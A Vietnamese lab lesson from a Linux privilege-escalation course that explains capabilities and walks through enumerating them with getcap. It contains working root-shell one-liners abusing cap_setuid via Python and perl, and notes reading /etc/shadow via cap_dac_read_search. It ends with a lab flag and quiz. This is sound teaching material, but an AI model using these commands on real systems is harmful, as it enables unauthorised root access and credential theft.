# 4. Linux capabilities

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu capabilities là "mảnh quyền của root", biết dò chúng, và khai thác `cap_setuid` để lên root.

**Lab:** container `cap`, cổng `2203`. **Flag:** `RTA{cap_setuid_nguy_hiem_nhu_suid}`

</div>

## Hiểu: vì sao có capabilities

Bit SUID (bài trước) là kiểu "được ăn cả, ngã về không": file SUID của root cho **toàn bộ** quyền root. Thường thì một chương trình chỉ cần *một* đặc quyền nhỏ, chứ không cần tất cả. Ví dụ `ping` cần mở socket mạng thô — chỉ một quyền — nhưng ngày xưa người ta phải cho nó SUID root, tức trao hết.

**Capabilities** chia quyền của root thành nhiều mảnh nhỏ, gắn được riêng lẻ lên từng file. Nhờ đó `ping` chỉ cần `cap_net_raw` thay vì cả quyền root. Đây là cải tiến *tốt cho bảo mật* — khi dùng đúng.

Vài capability đáng chú ý với kẻ tấn công:

| Capability | Cho phép | Hệ quả |
| --- | --- | --- |
| `cap_setuid` | Tự đổi UID của tiến trình | Đặt UID = 0 → thành root. Nguy hiểm ngang SUID. |
| `cap_dac_read_search` | Bỏ qua kiểm tra quyền khi đọc | Đọc mọi file, kể cả `/etc/shadow`. |
| `cap_dac_override` | Bỏ qua kiểm tra quyền khi ghi | Ghi đè mọi file. |
| `cap_sys_admin` | "Quyền quản trị" gộp nhiều thứ | Rất rộng, thường dẫn tới root. |
| `cap_sys_ptrace` | Gắn vào tiến trình khác | Chèn mã vào tiến trình root. |

Hậu tố cũng quan trọng: `cap_setuid+ep` nghĩa capability này **e**ffective (có hiệu lực ngay) và **p**ermitted (được phép). `+ep` là dạng "dùng được luôn".

## Hiểu: vì sao dễ bị bỏ sót

Điểm nguy hiểm: capability **không hiện ra khi bạn tìm file SUID.** Lệnh `find -perm -4000` hoàn toàn bỏ qua chúng. Một chương trình có `cap_setuid` trông như file thường trong `ls -l`. Vì thế phải dò riêng bằng `getcap`.

## Làm

### Bước 1 — Dò capabilities

```bash
/usr/sbin/getcap -r / 2>/dev/null
```

`-r` quét đệ quy từ `/`. Trên lab bạn sẽ thấy:

```
/usr/local/bin/python-monitor cap_setuid=ep
```

Một bản sao của Python có `cap_setuid`. Nghĩa là: chương trình Python này có thể tự đặt UID của mình thành bất kỳ giá trị nào — kể cả 0.

### Bước 2 — Khai thác `cap_setuid`

Python cho phép gọi `os.setuid()`. Vì binary có `cap_setuid`, lời gọi này thành công đặt UID = 0, rồi ta mở shell:

```bash
/usr/local/bin/python-monitor -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

Giải thích:
- `os.setuid(0)` — đặt UID thực của tiến trình thành 0 (root). Thành công *chỉ vì* binary có `cap_setuid`.
- `os.system("/bin/sh")` — mở shell, lúc này đã là root.

```bash
id            # uid=0(root)
cat /root/flag.txt
```

### Các binary khác cũng khai thác được

GTFOBins có mục **Capabilities** cho nhiều binary. Nguyên tắc chung:

```bash
# perl với cap_setuid
./perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'

# đọc file cấm với cap_dac_read_search (vd tar/gdb/...): tra GTFOBins
```

## Chứng minh

Lấy `RTA{cap_setuid_nguy_hiem_nhu_suid}` trên container `cap`.

**Câu hỏi vì sao:** Tên flag gợi ý rằng `cap_setuid` "nguy hiểm như SUID". Giải thích vì sao capability sinh ra để *tăng* an toàn lại có thể nguy hiểm ngang bit SUID cũ.

::: details Đáp án
Capabilities an toàn hơn *khi gắn đúng mảnh quyền tối thiểu* (vd `ping` chỉ cần `cap_net_raw`). Nhưng nếu ai đó gắn nhầm `cap_setuid` — mảnh quyền "đổi thành bất kỳ user nào" — thì về bản chất nó cho đúng cái mà SUID-root cho: khả năng trở thành root. Ý tưởng tốt (chia nhỏ quyền) không cứu được một cấu hình sai (chọn nhầm mảnh quyền quá mạnh). Thêm nữa, vì `getcap` không nằm trong thói quen của nhiều người, cấu hình sai này tồn tại lâu hơn mà không bị phát hiện.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Vì sao <code>find -perm -4000</code> bỏ sót chương trình có capability?</p>
<ul class="mcq-opts">
<li>Vì file đó bị ẩn</li>
<li>Vì cần quyền root mới thấy</li>
<li data-correct="true">Vì capability không phải bit SUID — phải dùng <code>getcap</code></li>
<li>Vì capability chỉ gắn trên thư mục</li>
</ul>
<div class="mcq-exp">

File có capability trông như file thường trong `ls`. Đây là vector hay bị bỏ sót nhất.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. <code>cap_setuid+ep</code> — chữ <code>e</code> và <code>p</code> nghĩa là gì?</p>
<ul class="mcq-opts">
<li data-correct="true">effective + permitted (dùng được ngay)</li>
<li>encrypted + protected</li>
<li>execute + print</li>
<li>elevated + privileged</li>
</ul>
<div class="mcq-exp">

`e` = có hiệu lực ngay, `p` = được phép. `+ep` là dạng dùng được luôn — nguy hiểm nhất.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Thấy <code>cap_dac_read_search</code> trên một bản sao <code>tar</code>, bạn dùng nó để?</p>
<ul class="mcq-opts">
<li>Đổi UID của mình thành 0</li>
<li>Mở socket mạng thô</li>
<li>Gắn vào tiến trình khác</li>
<li data-correct="true">Bỏ qua kiểm tra quyền đọc → đọc/nén file cấm như <code>/etc/shadow</code></li>
</ul>
<div class="mcq-exp">

`cap_dac_read_search` cho bỏ qua kiểm tra quyền khi đọc; dùng tar đọc shadow rồi crack offline.

</div>
</div>

→ Tiếp theo: [5. Cron job](/linux-privesc/cron)
